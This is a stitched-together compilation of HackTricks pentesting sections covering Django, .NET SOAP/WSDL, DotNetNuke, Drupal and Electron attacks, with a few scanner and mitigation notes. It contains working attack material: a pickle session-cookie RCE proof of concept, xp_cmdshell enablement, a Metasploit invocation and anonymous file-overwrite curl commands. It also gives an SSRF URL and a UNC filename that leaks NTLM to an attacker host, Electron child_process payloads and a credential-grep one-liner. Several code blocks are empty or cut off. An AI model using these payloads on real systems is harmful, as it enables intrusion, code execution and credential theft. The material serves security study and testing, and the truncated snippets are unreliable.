# Install npm install -g retire # Run cd /path/to/repo retire --colors
```

> Source: HackTricks

---

## Python

- [**Bandit**](https://github.com/PyCQA/bandit)**:** Bandit is a tool designed to find common security issues in Python code. To do this Bandit processes each file, builds an AST from it, and runs appropriate plugins against the AST nodes. Once Bandit has finished scanning all the files it generates a report.

```bash
# Install pip3 install bandit # Run bandit -r <path to folder>
```

- [**safety**](https://github.com/pyupio/safety): Safety checks Python dependencies for known security vulnerabilities and suggests the proper remediations for vulnerabilities detected. Safety can be run on developer machines, in CI/CD pipelines and on production systems.

```bash
# Install pip install safety # Run safety check
```

- [~~**Pyt**~~](https://github.com/python-security/pyt): Unmaintained.

> Source: HackTricks

---

## Rust

```bash
# Install cargo install cargo-audit # Run cargo audit #Update the Advisory Database cargo audit fetch
```

> Source: HackTricks

---

## Mapping proprietary RPC objects with Frida

Older multiplayer titles often embed home-grown RPC stacks on top of UDP. In *Anno 1404: Venice* this is implemented inside `NetComEngine3.dll` via the `RMC_CallMessage` dispatcher, which parses 5 fields from every datagram: | Field | Purpose | | --- | --- | | `ID` | RPC verb (16-bit) | | `Flags` | Transport modifiers (reliability, ordering) | | `Source` | Object ID of the caller | | `TargetObject` | Remote object instance | | `Method` | Method index inside the target class | Two helper functions – `ClassToMethodName()` and `TargetName()` – translate raw IDs into human-readable strings for logging. By brute-forcing 24‑bit object IDs and 16‑bit method IDs and calling those helpers we can enumerate the entire remotely reachable surface without traffic captures or symbol leaks. Frida surface enumerator (trimmed)

```javascript
'use strict'; const classToMethod = Module.getExportByName('NetComEngine3.dll', 'ClassToMethodName'); const targetName = Module.getExportByName('NetComEngine3.dll', 'TargetName');ary>
```

javascript 'use strict'; const classToMethod = Module.getExportByName('NetComEngine3.dll', 'ClassToMethodName'); const targetName = Module.getExportByName('NetComEngine3.dll', …

> Source: HackTricks

---

## Tips

- Use the engine’s own logging buffers (`WString::Format` in this case) to avoid reimplementing undocumented string encodings. - Dump `Flags` to identify reliability features (ACK, resend requests) before attempting fuzzing; custom UDP stacks frequently drop malformed packets silently. - Store the enumerated map – it serves as a fuzzing corpus and makes it obvious which objects manipulate the filesystem, world state, or in-game scripting.

> Source: HackTricks

---

## Defending / attacking other targets

- Look for RPC verbs named `SendFile`, `Upload`, `ShareSave`, etc., then intercept the serialization helper responsible for filenames or target directories. - Even if filenames are length-checked, many stacks forget to canonicalize `..\` or mixed `/` vs `\` sequences; brute-force all separators. - When the receiver stores files under the game install path, check ACLs via `icacls` to confirm whether an unprivileged user can drop code there.

> Source: HackTricks

---

## Cache Manipulation to RCE

Django's default cache storage method is [Python pickles](https://docs.python.org/3/library/pickle.html), which can lead to RCE if [untrusted input is unpickled](https://media.blackhat.com/bh-us-11/Slaviero/BH_US_11_Slaviero_Sour_Pickles_Slides.pdf). **If an attacker can gain write access to the cache, they can escalate this vulnerability to RCE on the underlying server**. Django cache is stored in one of four places: [Redis](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/redis.py#L12), [memory](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/locmem.py#L16), [files](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/filebased.py#L16), or a [database](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/db.py#L95). Cache stored in a Redis server or database are the most likely attack vectors (Redis injection and SQL injection), but an attacker may also be able to use file-based cache to turn an arbitrary write into RCE. Maintainers have marked this as a …

> Source: HackTricks

---

## Host Header / Password Reset Poisoning

Django uses the request host to build absolute URLs in several common patterns: password reset emails, canonical links, redirects, `request.build_absolute_uri()`, sitemap generation, and multitenant logic. The framework validates the host only when code goes through `request.get_host()`. Therefore, **applications that read `request.META['HTTP_HOST']` or trust `HTTP_X_FORWARDED_HOST` in custom middleware can reintroduce classic Host header poisoning bugs even when `ALLOWED_HOSTS` is configured**.

> Source: HackTricks

---

## High-value targets

* Password reset and email verification links generated from `request.build_absolute_uri()` * Cache keys or reverse-proxy cache variations that include the host * Tenancy / white-label logic that picks branding, callback URLs, or storage buckets from the host * CSRF logic in deployments with attacker-controlled subdomains or overly broad cookie domains

> Source: HackTricks

---

## Practical checks

```http
POST /accounts/password/reset/ HTTP/1.1 Host: attacker.tld X-Forwarded-Host: attacker.tld X-Forwarded-Proto: https
```

Watch for: * Reset links, absolute redirects, or preview URLs containing the injected host * `SuspiciousOperation` only for `Host`, while `X-Forwarded-Host` still reaches application code * Absolute URLs built from `request.META['HTTP_HOST']` instead of `request.get_host()` Django's own security docs explicitly note that fake Host values can be used for CSRF, cache poisoning, and poisoning links in emails, and that reading the host directly from `request.META` bypasses `ALLOWED_HOSTS` protection. Also remember the CSRF limitation: if an attacker controls a subdomain and can set cookies for the parent domain, they may be able to satisfy the CSRF cookie/token check for the main app.

> Source: HackTricks

---

## Pickle-Backed Signed Session Cookie RCE

If the application uses `SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'` together with `SESSION_SERIALIZER = 'django.contrib.sessions.serializers.PickleSerializer'` (or a custom serializer that deserialises pickle), Django will **unsign and unpickle attacker-controlled session data before view code runs**. In this configuration, a leaked `SECRET_KEY` immediately becomes an RCE primitive.

> Source: HackTricks

---

## Exploit Requirements

* The server uses the signed-cookie session backend (`django.contrib.sessions.backends.signed_cookies`). * The server uses `PickleSerializer`. * The attacker knows / can guess `settings.SECRET_KEY` (leaks via GitHub, `.env`, error pages, etc.).

> Source: HackTricks

---

## Proof-of-Concept

```python
#!/usr/bin/env python3 from django.contrib.sessions.serializers import PickleSerializer from django.core import signing import os, base64 class RCE(object): def __reduce__(self): return (os.system, ("id > /tmp/pwned",)) mal = signing.dumps(RCE(), key=b'SECRET_KEY_HERE', serializer=PickleSerializer) print(f"sessionid={mal}")
```

Send the resulting cookie, and the payload runs with the permissions of the WSGI worker. **Mitigations**: keep the default `JSONSerializer`, rotate `SECRET_KEY`/`SECRET_KEY_FALLBACKS`, and leave `SESSION_COOKIE_HTTPONLY` enabled. Django's own signing/session docs explicitly recommend JSON here because JSON serialization prevents pickle-based code execution even if the signing key is exposed.

> Source: HackTricks

---

## Recon and tooling

If the whole session is stored client-side, the `sessionid` cookie is usually a long signed blob rather than a short opaque session key from a server-side session store. That is the situation where `SECRET_KEY` guessing, reuse, or disclosure matters the most. [`badsecrets`](https://github.com/blacklanternsecurity/badsecrets) can test Django signed cookies against known or weak secrets:

```bash
pip install badsecrets badsecrets --url https://target.tld/ badsecrets '<sessionid_cookie_value>'
```

This is especially useful during wide scans for appliances or products that shipped with a hardcoded / tutorial `SECRET_KEY`, or after recovering a settings file from an LFI, debug page, or public repository.

> Source: HackTricks

---

## Recent (2023-2025) High-Impact Django CVEs Pentesters Should Check

These are useful as **version-gated testing hints**, but the important lesson is broader: recent Django SQLi fixes keep landing in places where developers assume "ORM == safe" while still passing attacker-controlled field names, JSON keys, or alias names into `*args` / `**kwargs`. * **CVE-2025-48432** – *Log injection via unescaped `request.path`* (fixed June 4 2025). Allows attackers to smuggle newlines/ANSI escape sequences into application logs and poison downstream log ingestion or analyst terminals. Patch level ≥ 4.2.22 / 5.1.10 / 5.2.2. * **CVE-2025-57833** – *SQL injection in `FilteredRelation` column aliases* (fixed September 3 2025). Dangerous pattern: attacker-controlled dictionary expansion into `QuerySet.annotate()` / `QuerySet.alias()` keyword arguments. * **CVE-2024-42005** – *SQL injection in `QuerySet.values()` / `values_list()` on `JSONField`* (fixed August 6 2024). Dangerous pattern: attacker-controlled JSON keys reaching `values(*user_keys)` or `values_list(*user_keys)`. * **CVE-2024-53908** – *SQL injection in direct `HasKey(lhs, rhs)` usage on Oracle* (fixed December 4 2024). The common `field__has_key='x'` syntax is unaffected; the risky case is hand-built …

> Source: HackTricks

---

## Server-Side Template Injection (SSTI)

The Django Template Language (DTL) is **Turing-complete**. If user-supplied data is rendered as a *template string* (for example by calling `Template(user_input).render()` or when `|safe`/`format_html()` removes auto-escaping), an attacker may achieve full SSTI → RCE.

> Source: HackTricks

---

## Also see: ReportLab/xhtml2pdf PDF export RCE

Applications built on Django commonly integrate xhtml2pdf/ReportLab to export views as PDF. When user-controlled HTML flows into PDF generation, rl_safe_eval may evaluate expressions inside triple brackets `[[[ ... ]]]` enabling code execution (CVE-2023-33733). Details, payloads, and mitigations:

> Source: HackTricks

---

## Context exfiltration when RCE is blocked

Even if object-walking to `subprocess.Popen` fails, DTL still exposes in-scope objects:

```django
{# confirm SSTI #} {# leak Gunicorn/UWSGI headers, cookies, proxy info #} {# QuerySet in the context? #} {# first row #} {# dumps dicts of every column (email/flags/plaintext passwords if stored) #}
```

`QuerySet.values()` coerces rows to dictionaries, bypassing `__str__` and exposing all fields returned by the queryset. This works even when direct Python execution is filtered. **Automation pattern**: authenticate, grab the CSRF token, save a marker-prefixed payload in any persistent field (e.g., username/profile bio), then request a view that renders it (AJAX endpoints like `/likes/<id>` are common). Parse a stable attribute (e.g., `title="..."`) to recover the rendered result and iterate payloads.

> Source: HackTricks

---

## Primitive to RCE

Django blocks direct access to `__import__`, but the Python object graph is reachable:

```django

```

Find the index of `subprocess.Popen` (≈400–500 depending on Python build) and execute arbitrary commands:

```django

```

A safer universal gadget is to iterate until `cls.__name__ == 'Popen'`. The same gadget works for **Debug Toolbar** or **Django-CMS** template rendering features that mishandle user input.

> Source: HackTricks

---

## Detection & hunting

- **Static analysis**: Grep for `ServiceDescriptionImporter`, `SoapHttpClientProtocol`, `HttpWebClientProtocol`, or `New-WebServiceProxy`. Trace how `Url` or WSDL inputs are sourced—anything user-controlled is a red flag. - **Runtime telemetry**: - Instrument proxy creation to log schemes; alert on `file`, `ftp`, or UNC values. - Monitor for the characteristic "Client found response content type of 'application/octet-stream'" errors after SOAP calls. - Watch for unexpected `.aspx/.cshtml/.ps1` writes under application directories performed by the web service identity. - **Network/file signals**: SMB connections initiated by web servers to attacker infrastructure, or sudden compilation of temporary proxy DLLs, often precede exploitation.

> Source: HackTricks

---

## .NET SOAP/WSDL Client Proxy Abuse — Mitigations

- **Enforce transport validation** before invoking any `HttpWebClientProtocol`-derived proxy:

```csharp
var uri = new Uri(proxy.Url); if (uri.Scheme != Uri.UriSchemeHttp && uri.Scheme != Uri.UriSchemeHttps) throw new InvalidOperationException("SOAP clients must stay on HTTP/S");
```

- **Sanitize imported WSDL**: Proxy downloads through a broker that rewrites or rejects `soap:address` entries that are not HTTP/S, drops unknown bindings, and forbids namespace payload tricks. - **Disable untrusted WSDL features**: Replace "upload a WSDL" conveniences with vetted, server-side templates or allowlists. - **Segregate write locations**: Ensure app pools cannot write into executable directories; use separate volumes for data vs. code so that file-write primitives do not become RCE. - **Harden NTLM exposure**: Disable outbound SMB where possible; otherwise enforce SMB signing, EPA and other relay mitigations.

> Source: HackTricks

---

## Root cause: HttpWebClientProtocol is scheme-agnostic

`WebClientProtocol.GetWebRequest()` does `var req = WebRequest.Create(uri)` and returns it untouched. `HttpWebClientProtocol.GetWebRequest()` tries `req as HttpWebRequest` to set HTTP-only fields, but it **still returns the original `req`** even when the cast fails. Therefore the runtime obeys whatever scheme is present in `Url`: - `http(s)://` → `HttpWebRequest` - `file:///` or `\\host\share\` → `FileWebRequest` - `ftp://` → `FtpWebRequest` `SoapHttpClientProtocol.Invoke()` then streams the SOAP POST body through whatever transport handler was selected, even if that means writing to disk or over SMB.

> Source: HackTricks

---

## TL;DR

- `SoapHttpClientProtocol`, `DiscoveryClientProtocol` and friends inherit from `HttpWebClientProtocol`, whose `GetWebRequest()` returns the scheme-agnostic `WebRequest` instance produced by `WebRequest.Create()` without enforcing `HttpWebRequest`. - If an attacker controls the proxy `Url`, the framework silently swaps in `FileWebRequest`, `FtpWebRequest` or UNC/SMB handlers, turning "HTTP" proxies into NTLM leak gadgets or arbitrary file writers. - Any feature that imports attacker-supplied WSDL with `ServiceDescriptionImporter` compounds the bug: the WSDL controls the generated proxy constructor, SOAP methods, complex types and namespaces, enabling pre-auth RCE (webshells, script drops) in products such as Barracuda Service Center RMM, Ivanti EPM, Umbraco 8, PowerShell and SSIS.

> Source: HackTricks

---

## Shaping the SOAP envelope for RCE

- **Complex type serialization**: Define custom structs in the WSDL so that when `XmlSerializer` re-emits them, they produce attacker-chosen element names/attributes. For ASPX webshell drops, craft types that serialize to:

```xml
<script runat="server"> // payload pulling `Request.QueryString["cmd"]` </script>
```

and point `Url` to `file:///.../webroot/shell.aspx` to gain RCE. - **Namespace injection**: Even when arguments are hard-coded (e.g., Umbraco Forms), namespaces declared in the WSDL (e.g., `xmlns:tns="http://host/service?x=@{...}"`) are copied verbatim into the SOAP envelope. Encoding payloads inside the namespace query string enables CSHTML Razor or PowerShell script drops without parameter control. These techniques powered the Barracuda Service Center RMM (CVE-2025-34392) exploit: an unauthenticated SOAP call supplied a malicious WSDL, set `soap12:address` to `file:///Program Files/.../SCMessaging/poc.aspx`, injected `<script runat="server">` via complex parameters, and uploaded a webshell that executed arbitrary `cmd.exe` commands.

> Source: HackTricks

---

## DotNetNuke (DNN)

If you enter as **administrator** in DNN it's easy to obtain **RCE**, however a number of *unauthenticated* and *post-auth* techniques have been published in the last few years. The following cheat-sheet collects the most useful primitives for both offensive and defensive work.

> Source: HackTricks

---

## Hardening Recommendations (Blue Team)

* **Upgrade** to at least **10.1.1**. Staying on **9.13.8/9.13.9** only closes the older SSRF class and still leaves later HTML-editor attack surface unaddressed. * If you must stay on 9.x, prefer the latest **9.13.x** build and put the CKE browser/upload endpoints behind upstream access controls. * Remove residual **`InstallWizard.aspx*`** files after installation. * Disable outbound SMB (ports **445/139**) egress. * Do not rely on DNN's login IP filters unless the edge proxy overwrites forwarding headers. * Block access to `/API/RemoteContentProxy` if unused. * Consider denying direct Internet access to `/Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/` when the editor is not needed externally.

> Source: HackTricks

---

## Via SQL console

Under **`Settings → SQL`** a built-in query window allows execution against the site database. On Microsoft SQL Server you can enable **`xp_cmdshell`** and spawn commands:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; GO xp_cmdshell 'whoami';
```

> Source: HackTricks

---

## Privilege Escalation on Windows

Once code execution is achieved as **IIS AppPool\<Site>**, common Windows privilege-escalation techniques apply. If the box is vulnerable you can leverage: * **PrintSpoofer** / **RoguePotato** / **GodPotato** when `SeImpersonatePrivilege` is present. * Token/service-account escape primitives such as **SharpEfsPotato** depending on OS build and patch level.

> Source: HackTricks

---

## Cookie Deserialization RCE  (CVE-2017-9822 & follow-ups)

*Affected versions ≤ 9.3.0-RC* `DNNPersonalization` is deserialized on every request when the built-in 404 handler is enabled. Crafted XML can therefore lead to arbitrary gadget chains and code execution. For gadget details and payload structure, check [this other page about .NET deserialization gadgets](../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md).

```
msf> use exploit/windows/http/dnn_cookie_deserialization_rce msf> set RHOSTS <target> msf> set LHOST <attacker_ip> msf> run
```

The module automatically chooses the right path for patched but still vulnerable versions (`CVE-2018-15811`, `CVE-2018-15812`, `CVE-2018-18325`, `CVE-2018-18326`). Useful operator notes: * A reliable trigger is any path that reaches the built-in DNN 404 page; the Metasploit module defaults to `/__`. * In `9.1.1`–`9.2.1`, **Verified Registration** leaks enough known plaintext (`{portalId}-{userId}` from the registration flow) to recover the weak DES-protected cookie material and re-exploit the bug. * In `9.2.0+`, exploitation also needs a valid `.DOTNETNUKE` session cookie. * In `9.2.2`–`9.3.0-RC`, `userId` became a GUID, so …

> Source: HackTricks

---

## Server-Side Request Forgery  (CVE-2025-32372)

*Affected versions < 9.13.8 – Patch released April 2025* A bypass of the older `DnnImageHandler` / remote-content validation logic enables an attacker to coerce the server to issue **arbitrary GET requests** (semi-blind SSRF). Practical impacts: * Internal port scan / metadata service discovery in cloud deployments. * Reach hosts otherwise firewalled from the Internet. * Revisit older SSRF bug classes (`CVE-2017-0929`, `CVE-2021-40186`) during patch diffing, because the same image-fetching feature has been fixed multiple times. The 2025 bypass was caused by **prefix-based alias validation** (`portal.example.com` incorrectly matching `portal.example.com.attacker.tld`) instead of exact host/path matching. Proof-of-concept (replace `TARGET`, `VALID-ALIAS`, and `ATTACKER`):

```
https://TARGET/API/RemoteContentProxy?url=http://VALID-ALIAS.ATTACKER/poc
```

The request is triggered in the background; use Burp Collaborator / Interactsh or a simple HTTP listener and watch for callbacks rather than expecting a full response body.

> Source: HackTricks

---

## Anonymous CKE Upload / Content Overwrite  (CVE-2025-64095)

*Affected versions < 10.1.1* The default HTML editor provider exposes `Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/FileUploader.ashx` to anonymous users. By sending `overrideFiles=1`, an attacker can replace existing portal assets without logging in.

```bash
curl -sk -X POST \ 'https://TARGET/Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/FileUploader.ashx' \ -F 'file=@logo.svg;type=image/svg+xml' \ -F 'storageFolderID=1' \ -F 'portalID=0' \ -F 'overrideFiles=1' \ -F 'mode=Default'
```

In the default configuration this is usually an **overwrite/defacement/stored-XSS** primitive rather than instant ASPX RCE: uploads commonly land in `Portals/_default/`, and public PoCs note that the default editor path typically accepts images / SVGs instead of arbitrary server-executable extensions.

> Source: HackTricks

---

## NTLM Hash Exposure via Unicode-normalized UNC filename  (CVE-2025-52488)

*Affected versions 6.0.0 – 9.x (< 10.0.1)* The same CKE upload surface can be abused with a filename that passes initial validation but **normalizes into a UNC path** later in the workflow. Public writeups highlight fullwidth Unicode characters such as `U+FF3C` and `U+FF0E`, which become backslashes and dots late enough to re-introduce a path like `\\attacker\share.jpg`.

```
filename="%EF%BC%BC%EF%BC%BCattacker%EF%BC%8Ecom%EF%BC%BCshare.jpg" # => \\attacker.com\share.jpg after normalization
```

That forces the Windows host to attempt outbound SMB authentication and leak NTLM material. Run **Responder** / **ntlmrelayx** and look for SMB callbacks instead of HTTP ones.

> Source: HackTricks

---

## IP Filter Bypass  (CVE-2025-52487)

If administrators rely on *Host/IP Filters* for admin portal protection, be aware that versions prior to **10.0.1** can be bypassed in reverse-proxy setups by manipulating forwarding headers such as `X-Forwarded-For`. Test the protected login flow through the same proxy path normal users hit, not only by talking directly to the origin.

> Source: HackTricks

---

## Version & Environment Enumeration

* Check the *X-DNN* HTTP response header – it usually discloses the exact platform version. * `GET /Documentation/License.txt` is still useful for rough version fingerprinting on many deployments. * The installation wizard leaks the version in `/Install/Install.aspx?mode=install` (accessible on very old installs). * `/API/PersonaBar/GetStatus` (9.x) returns a JSON blob containing `"dnnVersion"` for low-privilege users. * Probe `Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/` early: the default CKEditor provider is the attack surface behind the 2025 anonymous upload and NTLM-leak bugs. * Typical cookies you will see on a live instance: * `.DOTNETNUKE` – ASP.NET forms authentication ticket. * `DNNPersonalization` – contains XML/serialized user profile data (old versions – see RCE below).

> Source: HackTricks

---

## Automatic Tools

```bash
droopescan scan drupal -u http://drupal-site.local
```

`droopescan` fingerprints CMS versions, plug-ins, and themes; validate its findings manually because content filtering and customized paths can cause false results.

> Source: HackTricks

---

## Discovery

- Check **meta**

```bash
curl https://www.drupal.org/ | grep 'content="Drupal'
```

- **Node**: Drupal content entities of the node type represent items such as articles and pages. Canonical routes commonly use `/node/<nodeid>`, although aliases can hide that route.

```bash
curl drupal-site.com/node/1
```

> Source: HackTricks

---

## Hidden pages

Just find new pages by looking into **`/node/FUZZ`** where **`FUZZ`** is a number (from 1 to 1000 for example).

> Source: HackTricks

---

## Version

- Check `/CHANGELOG.txt`

```bash
curl -s http://drupal-site.local/CHANGELOG.txt | grep -m2 "" Drupal 7.57, 2018-02-21
```

> [!TIP] > Newer installs of Drupal by default block access to the `CHANGELOG.txt` and `README.txt` files.

> Source: HackTricks

---

## From XSS to RCE

- **Drupalwned** is a Drupal exploitation script whose documented chains can elevate XSS into RCE or other critical impact. Its documented targets include Drupal 7.x through 10.x, and it supports: - _**Privilege Escalation:**_ Creates an administrative user in Drupal. - _**(RCE) Upload Template:**_ Upload custom templates backdoored to Drupal.

> Source: HackTricks

---

## Read settings.php

```bash
find / -name settings.php -exec grep "drupal_hash_salt\|'database'\|'username'\|'password'\|'host'\|'port'\|'driver'\|'prefix'" {} \; 2>/dev/null
```

> Source: HackTricks

---

## **RCE: XSS + Old Chromium**

If the **Chromium** version bundled with the application is old and has known vulnerabilities, it may be possible to exploit it and turn XSS into RCE.\ You can see an example in this **writeup**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)

> Source: HackTricks

---

## **XSS Phishing via Internal URL regex bypass**

If you find XSS but **cannot trigger RCE or steal internal files**, you could still try to **steal credentials via phishing**. First, inspect the frontend code to determine what happens when a new URL is opened:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below) webContents.on("will-navigate", function (event, url) {} // opens the custom openInternally function (it is declared below)
```

The call to **`openInternally`** decides whether a platform link opens in the **desktop window** or a third-party resource opens in the system browser. If the function's URL allowlist regex can be bypassed—for example, because dots in a hostname were not escaped—an attacker could abuse XSS to open a convincing credential prompt on attacker-controlled infrastructure:

```html
<script> window.open("<http://subdomainagoogleq.com/index.html>") </script>
```

> Source: HackTricks

---

## Content Security Policy

Electron apps should have a **Content Security Policy (CSP)** to **prevent XSS attacks**. The **CSP** is a **security standard** that helps **prevent** the **execution** of **untrusted code** in the browser. It's usually **configured** in the **`main.js`** file or in the **`index.html`** template with the CSP inside a **meta tag**. For more information check:

> Source: HackTricks

---

## Electron Local Code Injection

If you can modify or instrument a locally installed Electron application, you may be able to make it execute arbitrary JavaScript. See:

> Source: HackTricks

---

## Electron Desktop Apps — Introduction

Electron combines a privileged **Node.js** main process with **Chromium** renderer processes. Electron is not a web browser: application code can deliberately expose capabilities such as filesystem and shell access, so loading untrusted content requires stricter boundary design than an ordinary website. Electron application code is commonly packaged in an `.asar` archive. Extract it before reviewing the source:

```bash
npx asar extract app.asar destfolder #Extract everything npx asar extract-file app.asar main.js #Extract just a file
```

The application's `package.json` identifies its main entry point. That file commonly creates renderer windows and sets their security-sensitive `webPreferences`.

```json
{ "name": "standard-notes", "main": "./app/index.js",
```

Electron has two principal process types: - Main Process (has complete access to NodeJS) - Renderer Process (should have NodeJS restricted access for security reasons) .png>) A **renderer process** will be a browser window loading a file:

```javascript
const { BrowserWindow } = require("electron") let win = new BrowserWindow() //Open Renderer Process win.loadURL(`file://path/to/index.html`)
```

The **main process** …

> Source: HackTricks

---

## Capture traffic

Modify the start-main configuration and add the use of a proxy such as:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

> Source: HackTricks

---

## Labs

In [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) you can find a lab to exploit vulnerable Electron apps. These commands help you work through the lab:

```bash
# Download apps from these URLs # Vuln to nodeIntegration https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip # Vuln to contextIsolation via preload script https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip # Vulnerable to IPC-based RCE https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip # Get inside the electron app and check for vulnerabilities npm audit # How to use electronegativity npm install @doyensec/electronegativity -g electronegativity -i vulnerable1 # Run an application from source code npm install -g electron cd vulnerable1 npm install npm start
```

> Source: HackTricks

---

## RCE via shell.openExternal

For more info about this examples check [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) and [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/) When deploying an Electron desktop application, ensuring the correct settings for `nodeIntegration` and `contextIsolation` is crucial. It's established that **client-side remote code execution (RCE)** targeting preload scripts or Electron's native code from the main process is effectively prevented with these settings in place. Upon a user interacting with links or opening new windows, specific event listeners are triggered, which are crucial for the application's security and functionality:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} webContents.on("will-navigate", function (event, url) {}
```

These listeners are **overridden by the desktop application** to implement its own **business logic**. The application evaluates whether a navigated link should be opened internally or in an external web browser. This decision is …

> Source: HackTricks

---

## RCE: Webview CSP + postMessage trust + local file loading (VS Code 1.63)

This real-world chain affected Visual Studio Code 1.63 (CVE-2021-43908) and demonstrates how a single markdown-driven XSS in a webview can be escalated to full RCE when CSP, postMessage, and scheme handlers are misconfigured. Public PoC: https://github.com/Sudistark/vscode-rce-electrovolt Attack chain overview - First XSS via webview CSP: The generated CSP included `style-src 'self' 'unsafe-inline'`, allowing inline/style-based injection in a `vscode-webview://` context. The payload beaconed to `/stealID` to exfiltrate the target webview’s extensionId. - Constructing target webview URL: Using the leaked ID to build `vscode-webview://<extensionId>/.../<publicUrl>`. - Second XSS via postMessage trust: The outer webview trusted `window.postMessage` without strict origin/type checks and loaded attacker HTML with `allowScripts: true`. - Local file loading via scheme/path rewriting: The payload rewrote `file:///...` to `vscode-file://vscode-app/...` and swapped `exploit.md` for `RCE.html`, abusing weak path validation to load a privileged local resource. - RCE in Node-enabled context: The loaded HTML executed with Node APIs available, yielding OS command execution. Example RCE primitive …

> Source: HackTricks

---

## Bypass click event

If there are restrictions applied when you click a link you might be able to bypass them **doing a middle click** instead of a regular left click

```javascript
window.addEventListener('click', (e) => {
```

> Source: HackTricks

---

## RCE: XSS + nodeIntegration

If the **nodeIntegration** is set to **on**, a web page's JavaScript can use Node.js features easily just by calling the `require()`. For example, the way to execute the calc application on Windows is:

```html
<script> require("child_process").exec("calc") // or top.require("child_process").exec("open /System/Applications/Calculator.app") </script>
```

<figure><img src="../../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## RCE: preload

The script indicated in this setting is l**oaded before other scripts in the renderer**, so it has **unlimited access to Node APIs**:

```javascript
new BrowserWindow{ webPreferences: { nodeIntegration: false, preload: _path2.default.join(__dirname, 'perload.js'), } });
```

Therefore, the script can export node-features to pages:

```
javascript:preload.js typeof require === "function" window.runCalc = function () { require("child_process").exec("calc") }
```

```
html:index.html <body> <script> typeof require === "undefined" runCalc() </script> </body>
```

> [!NOTE] > **If `contextIsolation` is on, this won't work**

> Source: HackTricks

---

## RCE: webviewTag + vulnerable preload IPC + shell.openExternal

This vuln can be found in **[this report](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**. The **webviewTag** is a **deprecated feature** that allows the use of **NodeJS** in the **renderer process**, which should be disabled as it allows to load a script inside the preload context like:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Therefore, an attacker that manages to load an arbitrary page could use that tag to **load an arbitrary preload script**. This preload script was abused then to call a **vulnerable IPC service (`skype-new-window`)** which was calling calling **`shell.openExternal`** to get RCE:

```javascript
(async() => { const { ipcRenderer } = require("electron"); await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH"); setTimeout(async () => { const username = process.execPath.match(/C:\\Users\\([^\\]+)/); await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`); }, 5000); })();
```

> Source: HackTricks

---

## Reading Internal Files: XSS + contextIsolation

**Disabling `contextIsolation` enables the use of `<webview>` tags**, similar to `<iframe>`, for reading and exfiltrating local files. An example provided demonstrates how to exploit this vulnerability to read the contents of internal files: .png>) Further, another method for **reading an internal file** is shared, highlighting a critical local file read vulnerability in an Electron desktop app. This involves injecting a script to exploit the application and exfiltrate data:

```html
<h1> pwn <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe> <script type="text/javascript"> function j() { alert( "pwned contents of /etc/hosts :\n\n " + frames[0].document.body.innerText ) } </script> </h1>
```

> Source: HackTricks

---

## Remote module

The Electron Remote module allows **renderer processes to access main process APIs**, facilitating communication within an Electron application. However, enabling this module introduces significant security risks. It expands the application's attack surface, making it more susceptible to vulnerabilities such as cross-site scripting (XSS) attacks. > [!TIP] > Although the **remote** module exposes some APIs from main to renderer processes, it's not straight forward to get RCE just only abusing the components. However, the components might expose sensitive information. > [!WARNING] > Many apps that still use the remote module do it in a way that **require NodeIntegration to be enabled** in the renderer process, which is a **huge security risk**. Electron's built-in `remote` module was deprecated and then removed; applications that still need its model may use the separate `@electron/remote` package. Because of the security and performance implications, avoid exposing remote-style capabilities to untrusted renderers. With `@electron/remote`, it must first be **initialized in the main process**: ```javascript const remoteMain = require('@electron/remote/main') remoteMain.initialize() …
```

> Source: HackTricks

---

## Shell.showItemInFolder

This function shows the given file in a file manager. On affected platforms and versions, that interaction **could automatically execute the file**. For more information check [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)

> Source: HackTricks

---

## VS Code / github.dev: synthetic webview shortcuts + declarative extension command bridges

A different VS Code webview escape class appeared in June 2026: **untrusted JavaScript inside a notebook/preview webview could synthesize privileged global shortcuts** because the webview preload forwarded `keydown` data to the host workbench and the host handled it as real user input. This is part of a broader history of IDE trust-boundary attacks in which project-controlled content reaches privileged editor features.

> Source: HackTricks

---

## Audit notes

